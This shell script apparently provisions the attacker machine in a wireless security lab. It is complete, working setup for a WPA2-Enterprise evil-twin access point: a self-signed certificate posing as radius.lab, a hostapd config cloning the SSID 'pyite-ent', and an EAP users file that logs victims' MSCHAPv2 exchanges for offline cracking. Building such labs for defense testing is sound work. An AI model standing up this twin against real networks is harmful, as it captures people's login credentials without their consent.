#!/bin/sh
# attacker: a laptop with its own radio (wlan0), attached after deploy. role: attacker.
# Starting state: the evil-twin tools are prepared but the twin is NOT on the air (wlan0 does not exist
# until the platform attaches the radio). The evil-twin lab's "run the evil twin" attack starts it.
# The twin's certificate is the attacker's own self-signed one (CN=radius.lab, to look convincing) —
# it is NOT signed by the lab CA, which is the whole point. Its defense tests run only inside this lab.
pkill lldpd 2>/dev/null
sysctl -qw net.ipv6.conf.all.disable_ipv6=1
ip route del default dev eth0 2>/dev/null || true
mkdir -p /opt/twin
cd /opt/twin
# A self-signed certificate that merely claims to be radius.lab (no CA vouches for it).
openssl ecparam -name prime256v1 -genkey -noout -out twin.key 2>/dev/null
openssl req -x509 -new -key twin.key -sha256 -days 2 -subj "/CN=radius.lab" -out twin.crt 2>/dev/null
# Accept any identity and run PEAP/MSCHAPv2, so a victim's inner exchange is captured in the log.
# Phase 1: any outer identity may start PEAP. Phase 2 ([2]): the empty-prefix wildcard ""* matches any
# inner identity and offers MSCHAPV2 with a decoy password. The twin cannot verify the response (it does
# not know the real password), but the victim's challenge, peer-challenge and NT-Response are logged
# before the failure: that captured exchange is what an attacker cracks offline.
cat > eap_users <<'EU'
*	PEAP
""*	MSCHAPV2	"decoy"	[2]
EU
# The twin's access point config: same SSID as the real network, a different channel, its own EAP server.
cat > twin.conf <<'CONF'
interface=wlan0
driver=nl80211
ssid=pyite-ent
hw_mode=g
channel=1
wpa=2
wpa_key_mgmt=WPA-EAP
rsn_pairwise=CCMP
ieee8021x=1
eap_server=1
eap_user_file=/opt/twin/eap_users
ca_cert=/opt/twin/twin.crt
server_cert=/opt/twin/twin.crt
private_key=/opt/twin/twin.key
ctrl_interface=/var/run/hostapd
CONF
# The script the attack test runs to put the twin on the air and start a fresh log.
cat > /opt/twin/run.sh <<'RUN'
#!/bin/sh
pkill -x hostapd 2>/dev/null; for i in $(seq 50); do pgrep -x hostapd >/dev/null || break; sleep 0.2; done
: > /var/log/twin.log
ip link set wlan0 up 2>/dev/null || true
hostapd -dd /opt/twin/twin.conf > /var/log/twin.log 2>&1 &
sleep 2
echo "evil twin on the air: SSID pyite-ent, channel 1"
RUN
chmod +x /opt/twin/run.sh
